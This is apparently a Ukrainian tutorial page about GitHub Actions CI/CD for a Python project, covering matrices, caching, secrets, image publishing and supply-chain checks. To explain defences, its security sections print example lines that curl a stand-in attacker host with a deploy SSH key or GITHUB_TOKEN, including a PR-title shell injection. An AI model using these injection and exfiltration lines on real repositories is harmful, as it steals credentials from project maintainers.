---
title: "Що таке CI/CD: GitHub Actions для Python з прикладами"
description: "CI/CD простими словами: GitHub Actions для Python, тести на кількох версіях, база в services, кеш, секрети, збірка Docker-образу і підтвердження деплою."
---

# Що таке CI/CD: GitHub Actions для Python з прикладами

**Коротко.** CI – це автоматична перевірка кожної зміни: сервер бере чисту машину, встановлює залежності й запускає тести. CD – це автоматична доставка перевіреної версії. У GitHub Actions усе описує файл у `.github/workflows/`: коли запускати, які кроки виконати і що потрібно перед деплоєм.

> **Що ти винесеш з цього розділу.** Ти зрозумієш, навіщо перевіряти кожну зміну на чужій, чистій машині, а не на своєму ноутбуці. Спершу збереш «CI руками»: скрипт на простому Python, який запускає лінтер і тести в чистих контейнерах на кількох версіях Python, — і він одразу знайде справжню помилку. Потім побачиш, чого такому скрипту бракує, і як те саме описує GitHub Actions: події, граф jobs і їхні виходи, матриця з `include`, `services`, кеш і артефакти, секрети й права, публікація образу, environments з підтвердженням людиною, перевірка ланцюга постачання і перевірка самого workflow до push. Код: [`examples/docker_ci/ci/ci_by_hand.py`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/ci/ci_by_hand.py), [`examples/docker_ci/workflows/`](https://github.com/NikoriakViktor/news_hub/tree/main/examples/docker_ci/workflows), [`.github/workflows/news_hub.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/.github/workflows/news_hub.yml); версії: Docker 29.1, actionlint 1.7.12, uv 0.13, gitleaks 8.30.

## Історія: «у мене тести зелені» { #story }

News Hub уже живе на сервері ([uvicorn, nginx і HTTPS](production_server.md)). Тарас допомагає Дмитрові з тестами: додає в них нову залежність, запускає `pytest` у себе — зелено — і зливає зміну в `main`. Наступного ранку Дмитро оновлює код на своєму ноутбуці і не може навіть встановити залежності. А ввечері Тарас питає, чому на сервері досі стара версія: хтось із двох мав зібрати новий образ, але жоден не пам'ятає, хто.

??? question "Подумай: Тарас чесно запустив тести. Що саме його «зелено» довело, а що — ні?"
    Довело лише одне: **на ноутбуці Тараса**, з **його** версією Python, **його** вже встановленими пакетами й **його** файлами код проходить тести. Не довело:

    - що на іншій версії Python залежності взагалі встановлюються;
    - що він не забув закомітити файл, який лежить у нього локально;
    - що на сервер потрапить **саме цей** перевірений код, а не щось інше.

    Потрібна перевірка, яка йде **на чистій машині**, **щоразу**, **однаково для всіх** — і результат якої видно в самому PR.

## Спершу — простий Python: CI руками { #plain-python }

Спробуймо самі. Скрипт [`ci_by_hand.py`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/ci/ci_by_hand.py) робить те, що мав би зробити Тарас: запускає лінтер, а потім тести застосунку прикладу на кількох версіях Python, кожну — у **чистому** контейнері `python:<версія>-slim`. З ноутбука туди потрапляє лише код, змонтований для читання:

```python title="examples/docker_ci/ci/ci_by_hand.py (фрагмент)"
def in_clean_container(python: str, script: str) -> tuple[int, str, float]:
    cmd = [
        "docker", "run", "--rm",
        "-v", f"{ROOT}:/w:ro", "-w", "/w/app",
        ...
        f"python:{python}-slim", "sh", "-c", script,
    ]
    start = time.perf_counter()
    done = subprocess.run(cmd, check=False, capture_output=True, text=True)
    output = (done.stdout + done.stderr).strip().splitlines()
    return done.returncode, output[-1] if output else "", time.perf_counter() - start


def main() -> int:
    code, last, took = in_clean_container("3.13", "pip install -q ruff && ruff check --no-cache --extend-ignore EXE002 .")
    if code != 0:
        return 1                          # без лінту тести не запускаємо

    for python in PYTHONS:                # ["3.11", "3.13", "3.14"] або версії з командного рядка
        code, last, took = in_clean_container(
            python,
            "pip install -q -r requirements.txt -r requirements-dev.txt && pytest -q -p no:cacheprovider",
        )
        ...
```

Перший запуск — на Python 3.10 (так колись було записано в матриці прикладу) і 3.13:

```text
$ python ci/ci_by_hand.py 3.10 3.13
lint (ruff)          exit=0    3.8 с   All checks passed!
pytest · Python 3.10  exit=1    4.4 с   ERROR: No matching distribution found for httpx2>=2.16
pytest · Python 3.13  exit=0   14.3 с   3 passed in 0.33s
підсумок: впало на ['3.10']
```

??? question "Подумай: тести на 3.13 пройшли. Що сталося на 3.10, і чому Тарас цього не побачив?"
    На 3.10 тести навіть не запустилися: `pip` не знайшов пакета `httpx2>=2.16`. У цього пакета `requires_python = ">=3.11"`, тож для Python 3.10 його версій просто немає. Тарас працює на новішому Python, і в нього все встановилось. Саме так ламається «у мене працює»: не код, а **середовище**.

    Цю помилку скрипт знайшов по-справжньому: матриця прикладу [`workflows/ci.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/workflows/ci.yml) містила `3.10`, хоча залежності тестів її вже не підтримували. Після цього запуску найнижчою версією в матриці стала 3.11.

Із правильним набором версій:

```text
$ time python ci/ci_by_hand.py
lint (ruff)          exit=0    3.2 с   All checks passed!
pytest · Python 3.11  exit=0   14.3 с   3 passed in 0.34s
pytest · Python 3.13  exit=0   13.9 с   3 passed in 0.33s
pytest · Python 3.14  exit=0   15.5 с   3 passed in 0.33s
підсумок: усе зелене

real	0m49.647s
```

Одна дрібниця теж справжня: без `--extend-ignore EXE002` ruff у контейнері скаржився `The file is executable but no shebang is present`. Код лежить на диску Windows (`/mnt/c` у WSL), і там усі файли виглядають виконуваними, а в git і на GitHub — ні. Навіть «чистий контейнер» на твоєму ноутбуці не до кінця чистий.

??? question "Подумай: скрипт працює і знаходить помилки. Чому команди однаково не обходяться ним?"
    - **Його треба не забути запустити.** Тарас забув би й цього разу. Перевірка, яку запускає людина, — не перевірка.
    - **Результат бачить лише той, хто запустив.** У PR не видно, що тести пройшли, і нічим не заборонити злиття, якщо не пройшли.
    - **Повільно й послідовно.** 50 секунд на ноутбуці, версії одна за одною. А ще потрібні Redis і PostgreSQL для справжніх тестів.
    - **Немає доставки.** Скрипт нічого не збирає і нікуди не публікує; образ для сервера знову хтось має зібрати руками.
    - **Немає секретів і прав.** Щоб публікувати образ чи деплоїти, скрипту знадобляться ключі — і лежатимуть вони на чиємусь ноутбуці.
    - **Ноутбук — не чиста машина**, як показав `EXE002`.

    Усе це закриває сервіс, який запускає такі перевірки сам, на кожну зміну, на чистих машинах, і показує результат у PR. Для GitHub це **GitHub Actions**.

## Ідея: контроль на конвеєрі { #idea }

Уяви фабрику. Робітник зібрав деталь і каже: «Вона в порядку, я перевірив». Якщо фабрика вірить кожному на слово, рано чи пізно бракована деталь потрапить до покупця. Тому на конвеєрі стоїть **пост контролю**: кожна деталь проходить ті самі вимірювання, тим самим інструментом, і без штампа «перевірено» далі не їде. Робітник не може «забути» пройти контроль — конвеєр сам везе деталь туди.

- **CI** (continuous integration, безперервна інтеграція) — пост контролю: кожна зміна (push, PR) автоматично проходить лінтер, тести, збірку на чистій машині.
- **CD** (continuous delivery/deployment) — пакування й доставка: з перевіреного коміту збирається артефакт (у нас — образ), отримує незмінний «штрихкод» (digest `sha256:…`) і доставляється до сервера. Доставляють **саме ту** коробку, яку перевіряли.

У GitHub Actions ці поняття мають конкретні назви:

- **Workflow** — YAML-файл у `.github/workflows/`: увесь конвеєр.
- **Подія** (`on:`) — що запускає конвеєр: push, PR, тег, розклад, кнопка.
- **Job** — один пост конвеєра: окрема **чиста** віртуальна машина (runner). Jobs ідуть паралельно, якщо не сказано інакше.
- **Step** — крок усередині job: команда `run:` або готова дія `uses:`.
- **Action** — готовий крок, написаний кимось: `actions/checkout`, `actions/setup-python`, `docker/build-push-action`.

## Проблема { #problem }

«На моєму комп'ютері працює» не означає, що працює на чистій машині, на іншій версії Python, з PostgreSQL замість SQLite. І вже точно не означає, що на сервер потрапить саме той код, який перевіряли. CI запускає перевірки на кожну зміну. CD робить з перевіреного коміту артефакт, наприклад образ, і доставляє його.

На [кроці 12](../tutorials/12_ci_cd/index.md) збудовано CI/CD News Hub: тригери й `paths`, `concurrency`, дві версії Python, мінімальні версії залежностей, PostgreSQL у `services`, `mypy`, smoke-тест стеку, права `GITHUB_TOKEN`, публікація в `ghcr.io`. Ця сторінка описує GitHub Actions загалом: граф jobs і їхні виходи, матрицю з `include`, кеш і артефакти, environments з підтвердженням людиною, а також перевірку workflow до push.

## Ментальна модель { #mental-model }

```mermaid
flowchart TD
    classDef step     fill:#eceff1,stroke:#546e7a,stroke-width:1px,color:#1a1a1a;
    classDef decision fill:#e3f2fd,stroke:#1565c0,stroke-width:2px,color:#1a1a1a;
    classDef success  fill:#e8f5e9,stroke:#2e7d32,stroke-width:2px,color:#1a1a1a;
    classDef error    fill:#ffebee,stroke:#c62828,stroke-width:3px,color:#1a1a1a;
    classDef warning  fill:#fff8e1,stroke:#e65100,stroke-width:2px,color:#1a1a1a;

    E["подія: pull_request,<br>push, тег, вручну"]
    L["lint"]
    T["test × матриця<br>services: Redis"]
    A["артефакт:<br>звіт JUnit"]
    I["image: збірка;<br>push — не для PR"]
    G{"environment<br>production"}
    H["людина: Approve"]
    D["deploy за digest"]
    E --> L --> T --> I
    T -.-> A
    I -->|"outputs.digest"| G
    G --> H --> D

    class E,L,T,I step
    class A step
    class G decision
    class H warning
    class D success
```

**Workflow** — граф **jobs**. Кожен job — окрема чиста машина, тому дані між jobs передаються явно: через `outputs` (короткі рядки) або артефакти (файли). `needs` задає порядок, `if` вирішує, чи запускати job. **Environment** — шлюз перед деплоєм: власні секрети, правила й, за потреби, підтвердження людиною.

Порівняй з нашим скриптом: `lint` → тести на кількох версіях — те саме, що `ci_by_hand.py`. Нове — `services` (Redis поруч з тестами), збірка образу, деплой і людина, яка його підтверджує.

Приклад сторінки — [`examples/docker_ci/workflows/ci.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/workflows/ci.yml): lint → тести в матриці з Redis → образ → деплой на staging і production.

!!! warning "Що перевірено"
    Приклад **не запускався на GitHub**: він лежить поза `.github/workflows/`, і GitHub його не бачить. Файл
    перевірено `actionlint` 1.7.12 разом із shellcheck (0 помилок). Ті самі кроки lint і pytest для версій
    матриці (3.11, 3.13, 3.14) пройдено локально в чистих контейнерах (`ci_by_hand.py` вище), без Redis.
    Як це працює на справжньому прогоні, видно на workflow News Hub ([крок 12](../tutorials/12_ci_cd/order_and_parallel.md#waves)).

## Події { #triggers }

Перше, чого бракувало скрипту: його треба було не забути запустити. У workflow це вирішує `on:` — список подій, на які GitHub запускає конвеєр сам.

```yaml title="ci.yml (фрагмент)"
on:
  push:
    branches: [main]
    tags: ["v*"]                       # випуск: git tag v1.2.0 && git push --tags
  pull_request:                        # PR у будь-яку гілку
  workflow_dispatch:                   # кнопка «Run workflow» у вкладці Actions
    inputs:
      deploy: { description: "Після збірки задеплоїти на staging", type: boolean, default: false }
```

??? question "Подумай: PR у твій репозиторій відкрив незнайомець зі свого форку. Workflow запускає його код. Що цей код не повинен отримати?"
    Секретів і права запису. Інакше будь-хто відкриє PR, де тест робить `curl https://зловмисник/?key=$DEPLOY_SSH_KEY`, і отримає ключ від твого сервера. Тому GitHub для `pull_request` з форку видає токен лише на читання і не передає секретів. А є тригер, який цей захист обходить, — і з ним треба бути обережним.

- **`pull_request`** запускає код з PR з **обмеженими правами**: для PR з форку `GITHUB_TOKEN` лише читає, секретів немає. Це правильний тригер для перевірок.
- **`pull_request_target`** запускає workflow з гілки, **куди** вливають PR, з повними правами й секретами. Якщо в ньому зробити `checkout` коду з PR і запустити його, чужий код отримає твої секрети. Його використовують лише для дій без чужого коду: мітки, коментарі.
- **`schedule`** (`cron: "0 3 * * 1"`) — нічні перевірки з новими версіями залежностей. Час у UTC, і запуск може запізнюватися.
- `branches`, `paths` і `concurrency` для PR розібрано на [кроці 12: коли CI запускається](../tutorials/12_ci_cd/triggers.md#pull-request).

## Jobs: `needs`, `if`, `outputs` { #jobs }

У скрипті все йшло одне за одним, бо так написано в циклі. У workflow jobs за замовчуванням ідуть **паралельно**, кожен на своїй машині. Порядок задає `needs`: «цей job чекає на той».

```yaml title="ci.yml (фрагмент)"
  image:
    needs: test
    outputs:
      digest: ${{ steps.build.outputs.digest }}       # крок з id: build
  deploy-production:
    needs: image                                      # не deploy-staging — див. нижче
    if: startsWith(github.ref, 'refs/tags/v')
    steps:
      - env:
          IMAGE: ghcr.io/${{ github.repository }}/example-app@${{ needs.image.outputs.digest }}
```

??? question "Подумай: job `image` зібрав образ на одній машині, а `deploy-production` працює на іншій, чистій. Як деплой дізнається, **який** образ розгортати?"
    Сам — ніяк: машини не мають спільного диска. Перший job має явно **віддати** значення, а другий — явно **взяти**. Для короткого рядка (digest образу) це `outputs`; для файлів — артефакти ([нижче](#artifacts)).

- **`outputs`** — рядки, які job віддає наступним через `needs.<job>.outputs.<ім'я>`. Тут це digest образу (`sha256:…`): деплой бере **той самий** образ, що зібрано й перевірено, а не «останній з тегом».
- **Пропущений `needs` пропускає й залежний job.** На тег `v*` job `deploy-staging` пропущено (його `if` вимагає `main`). Якби production залежав від staging, його теж було б пропущено, і реліз ніколи б не задеплоївся. Тому production залежить від `image`. Обійти правило можна через `if: always() && needs.x.result != 'failure'`, але це легко зробити неправильно.
- **Функції статусу.** Без них `if` неявно містить `success()`. `if: always()` запускає крок навіть після падіння (звіти, прибирання), `if: failure()` — лише після падіння (сповіщення), `if: cancelled()` — після скасування.
- Хвилі паралельних jobs, ціна паралельності й `timeout-minutes` — [крок 12: порядок і паралельність](../tutorials/12_ci_cd/order_and_parallel.md#needs).

## Матриця { #matrix }

У скрипті версії Python перелічено в списку `PYTHONS` і пройдено циклом, одна за одною. У workflow той самий список — **матриця**: GitHub створює з неї окремі jobs і запускає їх паралельно.

```yaml title="ci.yml (фрагмент)"
    continue-on-error: ${{ matrix.experimental }}
    strategy:
      fail-fast: false
      matrix:
        python: ["3.11", "3.13"]          # 3.11 — найнижча: httpx2 з requirements-dev.txt вимагає >=3.11
        experimental: [false]
        include:
          - python: "3.14"
            experimental: true
```

??? question "Подумай: скільки jobs створить ця матриця? Два значення `python`, одне `experimental` і ще один запис в `include`."
    Матриця — декартовий добуток: `python × experimental` = 2 × 1 = 2 jobs. Далі `include` для кожного запису шукає комбінацію, яку можна доповнити, **не змінюючи** наявних значень. `python: "3.14"` змінив би значення, тому стає **новою** комбінацією. Разом виходить 3 jobs:

| job | `matrix.python` | `matrix.experimental` | падіння блокує PR? |
|---|---|---|---|
| pytest · Python 3.11 | 3.11 | false | так |
| pytest · Python 3.13 | 3.13 | false | так |
| pytest · Python 3.14 | 3.14 | true | ні (`continue-on-error`) |

- **Найнижча версія — найважливіша.** Саме вона ловить помилку з історії: залежність, яка вже не підтримує старий Python. Найвища ловить застарілі API, які прибрали.
- **`exclude`** прибирає комбінації з добутку, наприклад `{os: windows-latest, python: "3.10"}`.
- **`fail-fast: false`** — упала одна версія, решта доходять до кінця. Так видно, чи проблема в одній версії, чи в усіх. За замовчуванням `true`: перше падіння скасовує інших.
- **Версії Python — рядками.** `3.10` без лапок YAML прочитає як число `3.1`.
- **`max-parallel`** обмежує, скільки комбінацій ідуть одночасно, якщо, наприклад, вони ділять зовнішній ресурс.
- Чому саме ці дві версії в News Hub і що ще дає перевірка мінімальних версій залежностей — [крок 12: що саме перевіряти](../tutorials/12_ci_cd/what_to_check.md#matrix).

## `services` { #services }

Наш скрипт запускав тести без Redis: тест `/visits` перевіряв лише гілку «Redis не задано». Щоб перевірити справжній лічильник, поруч з тестами потрібен Redis — як у Compose. У workflow це `services`:

```yaml title="ci.yml (фрагмент)"
    services:
      redis:
        image: redis:7-alpine
        ports: ["6379:6379"]
        options: >-
          --health-cmd "redis-cli ping"
          --health-interval 5s
    env:
      REDIS_URL: redis://localhost:6379/0
```

??? question "Подумай: у Compose API знаходив Redis за адресою `redis:6379`. Чому тут `localhost:6379`?"
    Бо тести тут запускаються **не в контейнері**, а просто на машині-runner. Контейнер Redis публікує порт на цю машину (`ports`), і з неї він доступний як `localhost`. Якщо сам job запустити в контейнері (`container:`), тоді обидва опиняться в одній мережі Docker, і адреса буде ім'ям сервісу — `redis:6379`, як у [Compose](compose.md#networks).

- Контейнер стартує до першого кроку, і runner **чекає healthcheck** з `options`. Без нього тести можуть стартувати раніше за Redis.
- `services` працюють лише на Linux-раннерах.
- PostgreSQL у `services`, `alembic check` і чому SQLite у тестах цього не замінює — [крок 12](../tutorials/12_ci_cd/what_to_check.md#postgres).

## Кеш { #cache }

У скрипті кожна версія Python щоразу встановлювала пакети з нуля — звідси 14 секунд на кожну. На GitHub машина теж щоразу чиста. Кеш зберігає між прогонами те, що довго завантажувати і легко відновити: пакети pip, шари Docker. Його знаходять за **ключем**.

```yaml title="ci.yml (фрагмент)"
      - uses: actions/setup-python@v6
        with:
          python-version: ${{ matrix.python }}
          cache: pip
          cache-dependency-path: ${{ env.APP_DIR }}/requirements*.txt   # ключ — хеш цих файлів
```

```yaml title=".github/workflows/docs.yml (фрагмент)"
      - run: echo "cache_id=$(date --utc '+%V')" >> $GITHUB_ENV      # номер тижня
      - uses: actions/cache@v4
        with:
          key: mkdocs-material-${{ env.cache_id }}
          path: ~/.cache
          restore-keys: |
            mkdocs-material-
```

??? question "Подумай: що станеться, якщо ключ кешу — просто `pip`, без хешу файлів?"
    Кеш збережеться один раз і більше ніколи не оновиться: ключ той самий, отже GitHub вважає, що кеш актуальний. Додав залежність у `requirements.txt` — pip щоразу завантажуватиме її заново, а кеш так і лишиться старим. Тому ключ будують з того, від чого залежить вміст кешу.

- **Ключ має змінюватися разом з тим, що кешуєш.** Хеш `requirements*.txt` змінився — кеш pip збирається заново. У `docs.yml` ключ — номер тижня: кеш оновлюється раз на тиждень.
- **`restore-keys`** — запасний префікс. Точного ключа немає, тож береться найсвіжіший кеш з префіксом `mkdocs-material-`, а наприкінці job зберігається новий.
- **Кеш шарів Docker**: `cache-from: type=gha` і `cache-to: type=gha,mode=max` у `docker/build-push-action` зберігають шари в кеші Actions. Без них кожен прогін встановлює залежності з нуля, бо машина щоразу чиста.
- **Кеш — не для результатів.** Його можуть витіснити (обмеження обсягу на репозиторій), і job не повинен від нього залежати. Результати, потрібні далі, передають артефактами.

## Артефакти { #artifacts }

Скрипт друкував лише останній рядок виводу. Коли тест падає, хочеться бачити повний звіт — і не в чужій консолі, а у вкладці прогону. Для файлів, які job створив і хоче віддати людині чи наступному job, є **артефакти**:

```yaml title="ci.yml (фрагмент)"
      - run: pytest -q --junitxml=junit-${{ matrix.python }}.xml
      - uses: actions/upload-artifact@v4
        if: always()                     # звіт потрібен саме тоді, коли тести впали
        with:
          name: junit-${{ matrix.python }}
          path: ${{ env.APP_DIR }}/junit-*.xml
          retention-days: 7
```

| | Кеш | Артефакт |
|---|---|---|
| для чого | прискорити наступні прогони | результат цього прогону: звіт, покриття, збірка |
| хто бачить | наступні прогони | людина у вкладці прогону, наступні jobs (`download-artifact`) |
| гарантія | може бути витіснений | зберігається `retention-days` |

- **`if: always()`.** Без нього крок після впалого `pytest` пропускається — і звіт зникає саме тоді, коли він потрібен.
- **`path` — від кореня робочої папки**, `defaults.run.working-directory` на `uses:` не діє. Звідси шлях `${{ env.APP_DIR }}/junit-*.xml`.
- **Ім'я — унікальне в межах прогону.** У матриці його роблять з `matrix.*`, інакше другий job впаде з конфліктом імен.
- Покриття як артефакт — вправа [кроку 12](../tutorials/12_ci_cd/checkpoint.md#coverage-artifact).

## Секрети, змінні, права { #secrets }

Щоб публікувати образ і деплоїти, workflow потрібні ключі. Скрипту на ноутбуці довелося б тримати їх у файлі. GitHub зберігає їх окремо від коду і показує в журналі як `***`:

| Що | Де задається | У workflow |
|---|---|---|
| секрет репозиторію | Settings → Secrets and variables → Actions | `${{ secrets.DEPLOY_SSH_KEY }}`; у журналі — `***` |
| секрет environment | Settings → Environments → `production` → secrets | лише в jobs з `environment: production` |
| змінна (не секрет) | Settings → Secrets and variables → **Variables** | `${{ vars.DEPLOY_HOST }}` |
| тимчасовий токен | видається кожному прогону | `${{ secrets.GITHUB_TOKEN }}`, права — блок `permissions` |

`permissions: contents: read` на весь workflow і окремі права для окремого job — [крок 12: права](../tutorials/12_ci_cd/permissions_and_publish.md#permissions).

??? question "Подумай: крок `run:` друкує заголовок PR через вираз `${{ github.event.pull_request.title }}`. Що буде, якщо заголовок придумав зловмисник?"
    Нехай крок такий:

    ```yaml
    - run: echo "${{ github.event.pull_request.title }}"
    ```

    а заголовок PR — `"; curl https://evil.example/?t=$GITHUB_TOKEN #`. Вираз `${{ … }}` GitHub підставляє в **текст скрипту** ще до запуску shell. Скрипт стане таким:

    ```bash
    echo ""; curl https://evil.example/?t=$GITHUB_TOKEN #"
    ```

    Заголовок PR перетворився на команду. Це ін'єкція, як SQL-ін'єкція, лише в shell.

Звідси три правила:

- **Дані з події — лише через `env`, не в `run:` напряму.** Через `env: TITLE: ${{ … }}` і `"$TITLE"` значення залишиться даними: shell отримає його як змінну, а не як частину коду. Так само передано `IMAGE`, `SSH_KEY`, `HOST` у деплої прикладу.
- **Дії сторонніх авторів фіксують за SHA коміту**: `uses: owner/action@<40 символів SHA>`. Тег `v3` власник може перенести на інший код. Для `actions/*` і `docker/*` достатньо тегу основної версії, для невідомих авторів потрібен SHA.
- **OIDC замість довгоживучих ключів хмари.** `permissions: id-token: write` дозволяє job отримати короткоживучий токен, який AWS, GCP чи Azure обмінюють на доступ. Ключа в секретах тоді немає зовсім.

## Публікація образу { #image }

Тепер CD — те, чого скрипт не робив зовсім. Перевірений код має стати образом у реєстрі, звідки його забере сервер.

```yaml title="ci.yml (фрагмент)"
      - id: meta
        uses: docker/metadata-action@v5
        with:
          images: ghcr.io/${{ github.repository }}/example-app
          tags: |
            type=ref,event=pr                  # pr-42
            type=semver,pattern={{version}}    # 1.2.0 з тегу v1.2.0
            type=sha                           # sha-1a2b3c4
      - id: build
        uses: docker/build-push-action@v6
        with:
          push: ${{ github.event_name != 'pull_request' }}
```

??? question "Подумай: на сервер деплоять тег `latest`. Між збіркою й деплоєм хтось злив ще один PR. Який образ отримає сервер?"
    Новіший — той, що зібрано з другого PR, хоча перевіряли й підтверджували перший. Тег — це **наклейка**, яку можна переклеїти на іншу коробку. Digest (`sha256:…`) — **штрихкод**, вирахуваний із самого вмісту образу: інший вміст — інший digest. Тому деплой бере digest з `outputs`.

- **PR лише збирає образ.** Так видно, що `Dockerfile` не зламано, а реєстр не засмічується образами з кожного PR. Від PR з форку push однаково не пройшов би: токен лише на читання.
- **Теги для людей, digest для машин.** `1.2.0` і `sha-…` зручні для читання й відкату. Деплой бере `@sha256:…` з `outputs`: тег можна перезаписати, digest — ні.
- **Сканування** (Trivy, Docker Scout) ставлять кроком між збіркою і push або окремим job над опублікованим digest ([сканування образу](docker_image.md#scan)).
- Логін у `ghcr.io` через `GITHUB_TOKEN`, ім'я пакета в нижньому регістрі, шлях від push до реєстру — [крок 12: публікація](../tutorials/12_ci_cd/permissions_and_publish.md#publish).

## Environments: шлюз перед деплоєм { #environments }

Останній пост конвеєра — деплой. Тут автоматика зупиняється перед дверима, і їх відчиняє людина.

```yaml title="ci.yml (фрагмент)"
  deploy-production:
    environment:
      name: production
      url: https://example.com
    concurrency:
      group: deploy-production
      cancel-in-progress: false
```

Environment створюють у Settings → Environments, і він додає до job:

- **Правила захисту**: обов'язкові рецензенти (job чекає, доки людина натисне «Approve»), затримка перед стартом, дозволені гілки й теги. Деплой у production з довільної гілки неможливий, навіть якщо хтось змінив workflow.
- **Власні секрети.** Ключ SSH production видно лише jobs з `environment: production`, і лише після підтвердження.
- **Історію деплоїв** з посиланням `url` на сторінці репозиторію.

??? question "Подумай: для перевірок PR `cancel-in-progress: true`, а для деплою — `false`. Чому не однаково?"
    Перевірка PR, яку змінив новий push, уже нікому не потрібна: її результат про старий код. Скасувати її — зекономити хвилини. А деплой, обірваний посередині, лишає сервер у невідомому стані: половина контейнерів нова, половина стара, міграція почалась і не закінчилась. Тому наступний деплой **чекає** попередній, а не обриває його.

Деплоїти автоматично чи вручну і що для цього має перевіряти CI — [крок 12: деплоїти автоматично?](../tutorials/12_ci_cd/permissions_and_publish.md#auto-deploy).

## Ланцюг постачання: lock, вразливості, секрети { #supply-chain }

Тести перевіряють **твій** код. Але в образ потрапляють ще 68 чужих пакетів, а в історію git — усе, що будь-коли комітили.

??? question "Подумай: що з цього не знайде жоден твій тест?"
    - Хтось додав пакет у `requirements.txt`, але забув перегенерувати lock — в образ поїхала стара версія.
    - У пакеті, який ти не міняв, учора знайшли вразливість.
    - Хтось закомітив ключ API, а наступним комітом видалив. У поточних файлах його немає, а в історії git він є, і його бачить кожен, хто клонував репозиторій.

    Тести тут безсилі: код працює. Потрібен окремий job, який перевіряє саме **залежності й історію**.

Приклад — job `supply-chain` у [`news_hub.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/.github/workflows/news_hub.yml) (крок 12):

```yaml title=".github/workflows/news_hub.yml (фрагмент)"
  supply-chain:
    name: залежності й секрети
    steps:
      - uses: actions/checkout@v5
        with:
          fetch-depth: 0             # уся історія: секрет, видалений наступним комітом, у git лишається
      - uses: astral-sh/setup-uv@v6
      - name: requirements.lock відповідає requirements.txt
        # uv бере версії з наявного lock: файл змінюється, лише коли змінився requirements.txt
        run: |
          uv pip compile requirements.txt --universal --python-version 3.11 --generate-hashes -o requirements.lock
          git diff --exit-code -- requirements.lock
      - name: відомі вразливості в залежностях образу (pip-audit, база PyPA)
        run: uvx pip-audit==2.10.1 -r requirements.lock --require-hashes --disable-pip --progress-spinner off
      - name: секрети в історії git (gitleaks; навчальні значення — .gitleaks.toml)
        working-directory: .
        run: >-
          docker run --rm --user "$(id -u):$(id -g)" -v "$PWD:/repo:ro"
          ghcr.io/gitleaks/gitleaks:v8.30.1 git /repo --config /repo/.gitleaks.toml --redact --no-banner
          --log-opts="--exclude=refs/remotes/origin/gh-pages --all"
  ...
  publish:
    needs: [tests, min-versions, postgres, types, supply-chain, docker]
```

**1. Lock синхронізований з `requirements.txt`.** Образ встановлює залежності з `requirements.lock` з `--require-hashes` ([образ](docker_image.md#news-hub)). Якщо хтось додав залежність у `requirements.txt` і забув перегенерувати lock, у CI все виглядатиме нормально, а на сервер поїдуть старі пакети. Перевірка використовує властивість `uv pip compile`: якщо файл `-o` уже існує, uv **віддає перевагу версіям, які в ньому записані**, поки вони задовольняють вимоги. Тому повторна генерація не «підтягує» нові релізи, а відтворює той самий файл. `git diff --exit-code` падає лише тоді, коли lock справді розійшовся з `requirements.txt`. У копії кроку 12 (uv 0.13.5):

```text
$ uv pip compile requirements.txt --universal --python-version 3.11 --generate-hashes -o requirements.lock   # без змін
lock in sync                                                       ← файл байт у байт той самий

$ echo 'tenacity>=8' >> requirements.txt && uv pip compile … -o requirements.lock
2028c2028,2030
<     # via google-genai
---
>     # via
>     #   -r requirements.txt
>     #   google-genai
exit=1                                                             ← tenacity уже був транзитивно, але lock змінився
```

Без наявного `-o` файла uv обрав би найновіші версії, і перевірка падала б з кожним новим релізом на PyPI. Щоб оновити залежності свідомо, запускають `uv pip compile … --upgrade` (або `--upgrade-package ім'я`) і комітять новий lock.

**2. Відомі вразливості.** `pip-audit` звіряє точні версії з lock з базою вразливостей Python-пакетів. `--require-hashes` і `--disable-pip` означають, що він бере версії саме з файла, нічого не розв'язуючи заново:

```text
$ uvx pip-audit==2.10.1 -r requirements.lock --require-hashes --disable-pip --progress-spinner off
No known vulnerabilities found
```

Це результат на день запуску. Завтра для тих самих версій може з'явитися CVE, і job упаде без жодної зміни в коді. Так і має бути: потрібно оновити пакет. Пакети Debian з базового образу `pip-audit` не бачить. Для них потрібен сканер образу ([сканування](docker_image.md#scan)).

**3. Секрети в історії.** `gitleaks git` перевіряє **всі коміти**, а не лише поточні файли. Тому `fetch-depth: 0`: за замовчуванням `actions/checkout` бере лише останній коміт, і сканер не побачив би історії. `--redact` не друкує знайдене значення в журнал CI, а `:ro` монтує репозиторій лише для читання. Повтор локально (з кореня репозиторію): `--log-opts` бере всі гілки, крім `gh-pages`: там лише зібрана книга, яку щоразу генерують з `main`, а історія цієї гілки — сотні мегабайтів повних копій сайту, і сканування з нею не вкладається в `timeout-minutes`.

```text
$ docker run --rm -v "$PWD:/repo:ro" ghcr.io/gitleaks/gitleaks:v8.30.1 git /repo --config /repo/.gitleaks.toml --redact --no-banner \
    --log-opts="--exclude=refs/remotes/origin/gh-pages --all"
INF 93 commits scanned.
INF scanned ~20743357 bytes (20.74 MB) in 3.3s
INF no leaks found
```

[`.gitleaks.toml`](https://github.com/NikoriakViktor/news_hub/blob/main/.gitleaks.toml) вмикає стандартні правила (`useDefault = true`) і дозволяє лише чотири **точні** навчальні значення: JWT з `alg: none` з тестів, демо-токен, одноразовий `JWT_SECRET` перевірочного стеку, явно підроблений секрет прикладу. Дозвіл за точним рядком, а не за папкою `tests/` чи `docs/`: справжній секрет, покладений туди, сканер однаково знайде. Якщо сканер знайшов справжній секрет, видалити його з історії недостатньо. Секрет змінюють і вважають скомпрометованим.

**4. Публікація чекає.** `supply-chain` стоїть у `needs` job `publish`. Образ з розсинхронізованим lock, з відомою вразливістю чи після коміту з секретом не потрапить у `ghcr.io`.

## Перевірка до push: `actionlint` { #actionlint }

Помилку у workflow зазвичай видно лише після push: прогін не стартує або падає через хвилину. А деякі помилки GitHub не покаже взагалі.

??? question "Подумай: у файлі [`workflows/broken.yml`](https://github.com/NikoriakViktor/news_hub/blob/main/examples/docker_ci/workflows/broken.yml) чотири помилки. Знайди їх, перш ніж дивитися вивід."

    ```yaml title="examples/docker_ci/workflows/broken.yml (без двох рядків коментаря на початку)"
    name: broken
    on: [pull_request]
    permissions:
      contents: read
      package: write
    jobs:
      test:
        runs-on: ubuntu-latest
        strategy:
          matrix:
            python: ["3.10", "3.13"]
        steps:
          - uses: actions/setup-python@v6
            with:
              python-version: ${{ matrix.pyhton }}
          - run: echo "title=${{ github.event.pull_request.title }}"
      deploy:
        needs: tests
        runs-on: ubuntu-latest
        steps:
          - run: echo ok
    ```

